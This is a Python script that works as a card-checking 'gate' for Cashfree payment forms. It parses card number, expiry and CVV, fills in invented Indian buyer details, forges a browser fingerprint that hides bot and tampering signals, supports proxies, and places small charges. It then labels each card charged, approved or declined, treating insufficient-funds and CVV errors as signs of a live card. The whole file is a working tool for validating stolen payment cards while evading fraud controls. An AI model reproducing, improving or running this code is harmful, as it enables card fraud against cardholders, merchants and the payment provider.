"""
Cashfree Payment Forms flow — requests-based, Termux compatible.
Clean raw response. No site/links. Only declined/approved/charged.
"""
import base64
import json
import os
import random
import re
import string
import sys
import time
import uuid
from urllib.parse import urlparse

try:
    import requests
except ImportError:
    print(json.dumps({"ok": False, "error": "pip3 install requests"}))
    sys.exit(1)


UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/158.0.0.0 Safari/537.36"
)
SEC_CH_UA = '"Chromium";v="158", "Not.A/Brand";v="24", "Brave";v="158"'

CHECKOUT_SESSION_URL = "https://api.cashfree.com/pg/view/sessions/checkout"
CARD_PAY_URL = "https://api.cashfree.com/checkout/api/checkouts/payments"

DEFAULT_SITE = "https://payments.cashfree.com/forms/payme_ranthambore"

FIRST_NAMES = [
    "Aarav", "Vivaan", "Aditya", "Vihaan", "Arjun", "Reyansh", "Sai",
    "Rohan", "Krishna", "Ishaan", "Kabir", "Anaya", "Aadhya", "Diya",
    "Ira", "Pihu", "Myra", "Sara", "Navya", "Riya", "Zoya", "Meera",
]
LAST_NAMES = [
    "Sharma", "Verma", "Gupta", "Mehta", "Kapoor", "Malhotra", "Chopra",
    "Nair", "Pillai", "Iyer", "Reddy", "Rao", "Das", "Sen", "Bose",
    "Joshi", "Patel", "Shah", "Singh", "Kumar", "Bhatt", "Desai",
]


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# RESPONSE MESSAGE EXTRACTOR — MISSING FUNCTION (FIX)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def response_message(resp):
    """Extract human-readable message from a requests response object."""
    if resp is None:
        return "No response"

    # Try JSON parse
    try:
        data = resp.json()
    except Exception:
        data = None

    if isinstance(data, dict):
        # Common message fields
        for key in (
            "message", "error", "detail", "description",
            "failure_message", "failureMessage", "error_message",
            "errorMessage", "status_description", "statusDescription",
            "gatewayMessage", "gateway_message", "reason",
            "txnStatus", "payment_status", "status",
        ):
            v = data.get(key)
            if isinstance(v, str) and v.strip():
                return v.strip()[:300]

        # Nested data.message
        inner = data.get("data")
        if isinstance(inner, dict):
            for key in (
                "message", "error", "detail", "description",
                "failure_message", "error_message", "status_description",
                "txnStatus", "payment_status",
            ):
                v = inner.get(key)
                if isinstance(v, str) and v.strip():
                    return v.strip()[:300]

        # Payment method error
        pm = data.get("payment_method")
        if isinstance(pm, dict):
            v = pm.get("message") or pm.get("error")
            if isinstance(v, str) and v.strip():
                return v.strip()[:300]

        # If errorCode present
        err_code = data.get("errorCode") or data.get("error_code")
        if err_code:
            return f"Error: {err_code}"

        return "Unknown response"

    # Fallback to raw text
    text = (getattr(resp, "text", "") or "").strip()
    if not text:
        return f"HTTP {getattr(resp, 'status_code', '?')}"

    # Strip HTML tags
    clean = re.sub(r"<[^>]+>", " ", text)
    clean = re.sub(r"\s+", " ", clean).strip()
    return clean[:300] or f"HTTP {getattr(resp, 'status_code', '?')}"


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def now_ms():
    return int(time.time() * 1000)


def b64(data):
    return base64.b64encode(data.encode()).decode()


def gen_name():
    return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)


def gen_phone():
    return random.choice("6789") + "".join(random.choices(string.digits, k=9))


def gen_email(first, last):
    styles = [
        lambda: f"{first.lower()}.{last.lower()}{random.randint(11, 99)}@gmail.com",
        lambda: f"{first.lower()}{last.lower()}{random.randint(100, 999)}@gmail.com",
        lambda: f"{first.lower()}_{last.lower()}{random.randint(1, 99)}@yahoo.com",
        lambda: f"{first.lower()}{random.randint(1000, 9999)}@outlook.com",
    ]
    return random.choice(styles)()


def gen_order_id(short_code="form"):
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=4))
    clean = re.sub(r"[^A-Za-z0-9]", "", short_code)[:20] or "form"
    return f"CFPay_{clean}_{suffix}_{now_ms()}"


def gen_device_ids():
    return str(uuid.uuid4()), uuid.uuid4().hex


def parse_card_input(raw):
    parts = [p.strip() for p in re.split(r"[|:/\s]+", raw.strip()) if p.strip()]
    if len(parts) < 4:
        return None
    cc = re.sub(r"\D", "", parts[0])
    mm = re.sub(r"\D", "", parts[1]).zfill(2)[:2]
    yy = re.sub(r"\D", "", parts[2])
    cvv = re.sub(r"\D", "", parts[3])
    if len(yy) == 4:
        yy = yy[-2:]
    if not cc.isdigit() or not mm.isdigit() or not yy.isdigit() or not cvv.isdigit():
        return None
    if not (12 <= len(cc) <= 19):
        return None
    if not (1 <= int(mm) <= 12):
        return None
    if len(yy) != 2 or len(cvv) not in (3, 4):
        return None
    return cc, mm, yy, cvv


def normalize_site(site):
    site = site.strip()
    if not site:
        return ""
    if not site.startswith("http://") and not site.startswith("https://"):
        site = "https://" + site
    return site


def extract_form_short_code(site):
    path = urlparse(site).path.rstrip("/")
    m = re.search(r"/forms/([^/?#]+)", path, re.I)
    if m:
        return m.group(1)
    return "cash"


def parse_amount(value):
    if value is None or value == "":
        return None
    try:
        if isinstance(value, str):
            cleaned = value.replace(",", "").strip()
            if cleaned == "":
                return None
            return float(cleaned)
        return float(value)
    except Exception:
        return None


def map_form_fields(form_fields):
    mapped = {}
    detected_amount = None
    extras = []
    for f in form_fields or []:
        if not isinstance(f, dict):
            continue
        fid = f.get("fieldId") or f.get("field_id") or f.get("id")
        try:
            fid = int(fid)
        except Exception:
            continue
        ftype = str(f.get("field_type") or f.get("fieldType") or "").upper()
        fname = str(f.get("field_name") or f.get("fieldName") or f.get("label") or "").lower()
        meta = f.get("meta_data") or f.get("metaData") or {}
        if not isinstance(meta, dict):
            meta = {}

        if "amount" not in mapped and ("AMOUNT" in ftype or "amount" in fname):
            mapped["amount"] = fid
            for key in ("amount", "value", "min_amount", "minAmount", "default_amount", "defaultAmount"):
                amt = parse_amount(meta.get(key))
                if amt and amt > 0:
                    detected_amount = amt
                    break
        elif "phone" not in mapped and ("PHONE" in ftype or "MOBILE" in ftype or "phone" in fname or "mobile" in fname):
            mapped["phone"] = fid
        elif "email" not in mapped and ("EMAIL" in ftype or "email" in fname):
            mapped["email"] = fid
        elif "name" not in mapped and ("NAME" in ftype or "name" in fname):
            mapped["name"] = fid
        else:
            extras.append({"fieldId": fid, "field_type": ftype, "field_name": fname,
                           "meta_data": meta, "required": bool(f.get("required", True))})
    return mapped, detected_amount, extras


def fetch_form_meta(session, site, short_code):
    parsed = urlparse(site)
    base = f"{parsed.scheme}://{parsed.netloc}"
    endpoints = [
        f"{base}/plpf/forms/pggrowthsvc/v1/forms/{short_code}",
        f"{base}/plpf/forms/pggrowthsvc/v1/payment-forms/{short_code}",
    ]
    for url in endpoints:
        try:
            r = session.get(url, headers={"accept": "application/json", "user-agent": UA}, timeout=20)
            if r.status_code >= 400:
                continue
            data = r.json()
            if isinstance(data, dict):
                top_amount = parse_amount(data.get("amount"))
                form_fields = data.get("form_fields") or data.get("formFields") or []
                mapped, field_amount, extras = map_form_fields(form_fields)
                if not mapped:
                    for v in data.values():
                        if isinstance(v, list) and v and isinstance(v[0], dict) and (
                                "fieldId" in v[0] or "field_type" in v[0] or "fieldType" in v[0]):
                            mapped, field_amount, extras = map_form_fields(v)
                            if mapped:
                                break
                amount = field_amount or top_amount
                if mapped or amount or extras:
                    return mapped, amount, extras
        except Exception:
            continue
    return {}, None, []


def default_value_for_extra(extra, city="Delhi"):
    name = str(extra.get("field_name") or "").lower()
    ftype = str(extra.get("field_type") or "").upper()
    if "city" in name or "address" in name or "location" in name:
        return city
    if "pin" in name or "zip" in name:
        return "110001"
    if "state" in name:
        return "Delhi"
    if "country" in name:
        return "India"
    if "TEXT" in ftype or "STRING" in ftype or not ftype:
        return "NA"
    return "NA"


def build_fingerprint():
    fp = {
        "architecture": 255, "audio_fingerprint": 35.5 + random.random(),
        "battery_percentage": "100.00%", "browser_anti_finger_printing_extension": "NA",
        "canvas_device_fingerprint": uuid.uuid4().hex, "cookie_enabled": True,
        "device_hash": uuid.uuid4().hex, "device_type": "Desktop",
        "flash_or_java_detected": False, "high_activity": True, "installed_bots": False,
        "installed_plugins": "Chromium PDF Viewer", "internet_type": "NA",
        "is_dev_tool_open": False, "model": "", "os_name": "Windows",
        "os_version": "Windows 10", "platform": "Win32",
        "privacy_settings": json.dumps({"doNotTrack": False, "localStorageDisabled": False,
                                        "cookiesDisabled": False, "thirdPartyCookiesBlocked": False,
                                        "fingerprintingResistance": False}),
        "private_browser": False, "private_mode": False, "region_language": "en-US",
        "region_timezone": random.choice(["Asia/Calcutta", "Asia/Kolkata"]),
        "region_timezone_offset": "+05:30", "sdov_version": 114,
        "screen_height": 800, "screen_width": 1280, "session_id": uuid.uuid4().hex,
        "tampering_detection": False, "user_agent": UA,
        "virtual_machine_detection": "NA", "visitor_id": "", "web_rtc_ips": "NA",
        "error_tracking": {"has_errors": False, "total_errors": 0,
                           "recent_errors": [], "failed_collectors": []},
    }
    fp["visitor_id"] = fp["device_hash"]
    return fp


def new_trace():
    return uuid.uuid4().hex


def sentry_headers(trace_id, public_key="ddac86bcd5ee49bea3c13ab4bdbe8be2",
                   release="dde17b8ae09cda37177b3b99479bf53bd13174bb"):
    return {
        "baggage": (f"sentry-environment=production,sentry-release={release},"
                    f"sentry-public_key={public_key},sentry-trace_id={trace_id},"
                    "sentry-sample_rate=0.1,sentry-sampled=true"),
        "sentry-trace": f"{trace_id}-{uuid.uuid4().hex[:16]}-1",
    }


def warmup_form(session, form_url):
    return session.get(form_url, headers={
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "user-agent": UA, "upgrade-insecure-requests": "1"}, timeout=30)


def post_track(session, form_url, short_code, merchant_order_id, customer_id):
    trace = new_trace()
    parsed = urlparse(form_url)
    domain = parsed.netloc or "payments.cashfree.com"
    track_url = f"{parsed.scheme}://{domain}/plpf/billgo/product-analytics/pform/{short_code}/track"
    payload = {
        "event_type": "PFormV2>/forms/:formId>click_pay",
        "metadata": {"merchantId": "", "merchantOrderId": merchant_order_id,
                     "customerId": customer_id, "source": "PFormV2", "shortCode": short_code},
        "user_id": "", "browser": "", "browser_version": "", "device_id": "",
        "os_name": "", "os_version": "", "platform": "", "device_brand": "",
        "device_model": "", "language": "", "page_url": form_url, "domain_url": domain,
        "screen_height": 800, "screen_width": 1280, "viewport_height": 779, "viewport_width": 793,
    }
    headers = {
        "accept": "*/*", "accept-language": "en-US,en;q=0.5", "cache-control": "no-cache",
        "content-type": "application/json", "origin": f"{parsed.scheme}://{domain}",
        "pragma": "no-cache", "priority": "u=1, i", "referer": form_url,
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
        "sec-gpc": "1", "user-agent": UA, "x-request-id": f"plpf-{uuid.uuid4()}",
    }
    headers.update(sentry_headers(trace))
    return session.post(track_url, headers=headers, data=json.dumps(payload), timeout=30)


def post_pform_pay(session, form_url, short_code, order_id, first_name, last_name,
                   email, phone, field_ids=None, amount=None, extras=None):
    trace = new_trace()
    parsed = urlparse(form_url)
    domain = parsed.netloc or "payments.cashfree.com"
    pay_url = f"{parsed.scheme}://{domain}/plpf/forms/pggrowthsvc/v1/payment-forms/{short_code}/payments"
    fids = {**(field_ids or {})}

    amt = parse_amount(amount)
    if not amt or amt <= 0:
        amt = 1.0
    amount_str = f"{amt:.2f}"
    amount_value = int(amt) if float(amt).is_integer() else amt

    form_data = []
    if "amount" in fids:
        form_data.append({"fieldId": fids["amount"], "value": amount_value})
    if "name" in fids:
        form_data.append({"fieldId": fids["name"], "value": f"{first_name} {last_name}"})
    if "email" in fids:
        form_data.append({"fieldId": fids["email"], "value": email})
    if "phone" in fids:
        form_data.append({"fieldId": fids["phone"], "value": str(phone), "meta_data": {"country_code": "+91"}})

    for extra in extras or []:
        fid = extra.get("fieldId")
        if not fid or any(x.get("fieldId") == fid for x in form_data):
            continue
        val = default_value_for_extra(extra)
        form_data.append({"fieldId": fid, "value": val})

    payload = {
        "amount": amount_str, "form_data": form_data,
        "orderPayRequestMeta": {"orderId": order_id,
                                "customerId": session.cookies.get("plpf_device_id", ""),
                                "source": "PFormV2"},
    }
    headers = {
        "accept": "*/*", "accept-language": "en-US,en;q=0.5", "cache-control": "no-cache",
        "content-type": "application/json", "origin": f"{parsed.scheme}://{domain}",
        "pragma": "no-cache", "priority": "u=1, i", "referer": form_url,
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
        "sec-gpc": "1", "user-agent": UA, "x-request-id": f"plpf-{uuid.uuid4()}",
    }
    headers.update(sentry_headers(trace))
    return session.post(pay_url, headers=headers, data=json.dumps(payload), timeout=30)


def extract_session_id(resp):
    def walk(obj):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if k in ("payment_session_id", "paymentSessionId") and isinstance(v, str):
                    return v
                found = walk(v)
                if found:
                    return found
        elif isinstance(obj, list):
            for item in obj:
                found = walk(item)
                if found:
                    return found
        return None
    try:
        return walk(resp.json())
    except Exception:
        pass
    text = getattr(resp, "text", "") or ""
    m = re.search(r'(session_[A-Za-z0-9_\-]{20,})', text)
    return m.group(1) if m else None


def open_checkout(session, payment_session_id):
    return session.post(CHECKOUT_SESSION_URL, headers={
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.5", "cache-control": "no-cache",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://payments.cashfree.com", "pragma": "no-cache",
        "priority": "u=0, i", "referer": "https://payments.cashfree.com/",
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"', "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate", "sec-fetch-site": "same-site",
        "sec-fetch-user": "?1", "sec-gpc": "1", "upgrade-insecure-requests": "1",
        "user-agent": UA,
    }, data=f"payment_session_id={payment_session_id}&platform=jspf-c-1.0.0-x-d-b-158-w-10.0", timeout=30)


def post_card_payment(session, card_number, holder, mm, yy, cvv, payment_session_id, fingerprint):
    trace = new_trace()
    risk_data = b64(json.dumps({"card_number_input_type": "manual input"}))
    payload = {
        "payment_method": {"card": {"channel": "post", "card_number": card_number,
                                    "card_holder_name": holder, "card_expiry_mm": mm,
                                    "card_expiry_yy": yy, "card_cvv": cvv, "dcc": False}},
        "save_instrument": False, "risk_data": risk_data, "reward_ids": [],
        "external_screening_token": "", "user_agent": UA,
    }
    headers = {
        "accept": "*/*", "accept-language": "en-US,en;q=0.5",
        "baggage": (f"sentry-environment=production,"
                    "sentry-release=45e21c6f754f151c204952c3785bb8e61283e7ab,"
                    "sentry-public_key=7156b73e0b0cbf2aefaac9a5eb5b9b03,"
                    f"sentry-trace_id={trace},"
                    "sentry-sample_rate=0.1,"
                    "sentry-transaction=%2F(checkout)%2Fpayment-method%2Fcard,"
                    "sentry-sampled=false"),
        "sentry-trace": f"{trace}-{uuid.uuid4().hex[:16]}-0",
        "cache-control": "no-cache", "content-type": "application/json",
        "origin": "https://api.cashfree.com", "pragma": "no-cache",
        "priority": "u=1, i",
        "referer": "https://api.cashfree.com/checkout/payment-method/card",
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"', "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
        "sec-gpc": "1", "user-agent": UA, "x-chxs-id": payment_session_id,
        "x-client-device": "desktop", "x-client-rendering-type": "web",
        "x-device-data": b64(json.dumps(fingerprint)),
        "x-device-id": fingerprint["device_hash"],
        "x-request-id": time.strftime("CH-%Y%m%d-%H%M%S-") + uuid.uuid4().hex[:6].upper(),
    }
    return session.post(CARD_PAY_URL, headers=headers, data=json.dumps(payload), timeout=30)


def mask(card_num):
    s = re.sub(r"\D", "", card_num or "")
    if len(s) < 10:
        return "*" * len(s)
    return f"{s[:6]}{'*' * (len(s) - 10)}{s[-4:]}"


def classify_response(msg: str, raw_data=None):
    up = (msg or "").upper()

    if isinstance(raw_data, dict):
        status = str(
            raw_data.get("status")
            or raw_data.get("payment_status")
            or (raw_data.get("data") or {}).get("payment_status")
            or ""
        ).upper()
        action = str(
            raw_data.get("action")
            or (raw_data.get("data") or {}).get("action")
            or ""
        ).upper()

        if any(x in status for x in ("SUCCESS", "PAID", "CHARGED", "CAPTURED")):
            return "charged", "CHARGED"
        if "SUCCESS" in action or "PAID" in action:
            return "charged", "CHARGED"
        if any(x in status for x in ("PENDING", "AUTH", "3DS", "OTP")):
            return "approved", "APPROVED"
        if "AUTH" in action or "CHALLENGE" in action:
            return "approved", "APPROVED"
        if any(x in status for x in ("FAILED", "DECLINED", "REJECTED", "CANCELLED", "ERROR")):
            return "declined", "DECLINED"
        if "FAILED" in action or "DECLINED" in action or "ERROR" in action:
            return "declined", "DECLINED"

    if "INSUFFICIENT" in up or "LOW FUNDS" in up:
        return "approved", "APPROVED"
    if "CVV" in up and ("INVALID" in up or "INCORRECT" in up):
        return "approved", "APPROVED"
    if "3DS" in up or "OTP" in up or "AUTHENTICATION" in up:
        return "approved", "APPROVED"
    if any(x in up for x in ("PAYMENT_SUCCESS", "SUCCESS", "PAID", "AUTHORIZED", "CAPTURED")):
        if "NOT SUCCESS" not in up and "UNSUCCESS" not in up:
            return "charged", "CHARGED"
    if any(x in up for x in (
        "PAYMENT_FAILED", "FAILED", "DECLINED", "REJECT", "DO NOT HONOR",
        "INVALID", "MODE NOT ENABLED", "NOT SUPPORTED", "CARD NOT SUPPORTED",
        "UNKNOWN ERROR"
    )):
        return "declined", "DECLINED"

    return "declined", "DECLINED"


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MAIN CHECK FUNCTION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def check(card_raw: str, site: str = DEFAULT_SITE, proxy: str = "") -> dict:
    t0 = time.time()
    parsed = parse_card_input(card_raw)
    if parsed is None:
        return {"ok": False, "gate": "CASHFREE_FORMS", "outcome": "error",
                "status_text": "INVALID_CARD", "stage": "parse",
                "message": "Format: cc|mm|yy|cvv", "card": card_raw[:20],
                "elapsed": round(time.time() - t0, 2), "raw_response": {}}
    cc, mm, yy, cvv = parsed

    site = normalize_site(site) or DEFAULT_SITE
    short_code = extract_form_short_code(site)
    first_name, last_name = gen_name()
    email = gen_email(first_name, last_name)
    phone = gen_phone()
    order_id = gen_order_id(short_code)
    fingerprint = build_fingerprint()

    device_id, visitor_id = gen_device_ids()
    session = requests.Session()
    session.headers["user-agent"] = UA
    parsed_site = urlparse(site)
    domain = parsed_site.netloc or "payments.cashfree.com"
    session.cookies.set("plpf_device_id", device_id, domain=domain)
    session.cookies.set("cf_visitorId", visitor_id, domain=domain)
    session.cookies.set("cf_visitorId", visitor_id, domain="api.cashfree.com")

    if proxy:
        p = proxy.strip()
        if "://" not in p:
            parts = p.split(":")
            if len(parts) == 4 and "@" not in p:
                p = f"http://{parts[0]}:{parts[1]}@{parts[2]}:{parts[3]}"
            else:
                p = "http://" + p
        session.proxies = {"http": p, "https": p}

    raw_all = {"short_code": short_code, "order_id": order_id}

    try:
        field_ids, form_amount, extras = fetch_form_meta(session, site, short_code)
        amount = form_amount if form_amount and form_amount > 0 else 1.0
        raw_all["amount"] = amount

        try:
            warmup_form(session, site)
        except Exception:
            pass

        if len(field_ids) < 3:
            m2, a2, e2 = fetch_form_meta(session, site, short_code)
            for k, v in m2.items():
                field_ids.setdefault(k, v)
            if not form_amount and a2:
                amount = a2
            if e2:
                known = {x.get("fieldId") for x in extras}
                for ex in e2:
                    if ex.get("fieldId") not in known:
                        extras.append(ex)

        r_pay = post_pform_pay(session, site, short_code, order_id,
                               first_name, last_name, email, phone,
                               field_ids=field_ids, amount=amount, extras=extras)
        try:
            raw_all["pay_resp"] = r_pay.json()
        except Exception:
            raw_all["pay_resp_text"] = (r_pay.text or "")[:300]

        payment_session_id = extract_session_id(r_pay)
        if not payment_session_id:
            msg = response_message(r_pay)
            return {"ok": False, "gate": "CASHFREE_FORMS", "outcome": "declined",
                    "status_text": "DECLINED", "stage": "session_create",
                    "message": msg, "card": mask(cc),
                    "amount_inr": amount,
                    "elapsed": round(time.time() - t0, 2),
                    "raw_response": {"error": "session_create_failed"}}

        raw_all["payment_session_id"] = payment_session_id

        try:
            post_track(session, site, short_code, order_id,
                       session.cookies.get("plpf_device_id", ""))
        except Exception:
            pass

        open_checkout(session, payment_session_id)
        card_resp = post_card_payment(session, cc, f"{first_name} {last_name}",
                                       mm, yy, cvv, payment_session_id, fingerprint)

        try:
            card_data = card_resp.json()
            if isinstance(card_data, dict):
                def _strip(d):
                    if isinstance(d, dict):
                        for k in ["url", "payment_link", "redirect", "link", "payment_url", "action"]:
                            if k in d: d.pop(k, None)
                        for v in d.values(): _strip(v)
                    elif isinstance(d, list):
                        for v in d: _strip(v)
                _strip(card_data)
            raw_all["card_resp"] = card_data
        except Exception:
            card_data = {}
            raw_all["card_resp_text"] = "Error parsing response"

        msg = response_message(card_resp)
        if msg and ("http" in msg or "url=" in msg.lower()):
            msg = "Declined" if "fail" in msg.lower() or "error" in msg.lower() else "Approved/Charged"

        outcome, status_text = classify_response(msg, card_data)
        elapsed = round(time.time() - t0, 2)

        return {"ok": outcome == "charged",
                "gate": "CASHFREE_FORMS",
                "outcome": outcome,
                "status_text": status_text,
                "gateway_status": status_text,
                "message": msg[:300],
                "amount_inr": amount,
                "currency": "INR",
                "card": mask(cc),
                "elapsed": elapsed,
                "raw_response": raw_all}

    except Exception as e:
        return {"ok": False, "gate": "CASHFREE_FORMS", "outcome": "error",
                "status_text": "ERROR", "stage": "flow",
                "message": str(e)[:300], "card": mask(cc),
                "elapsed": round(time.time() - t0, 2),
                "raw_response": raw_all}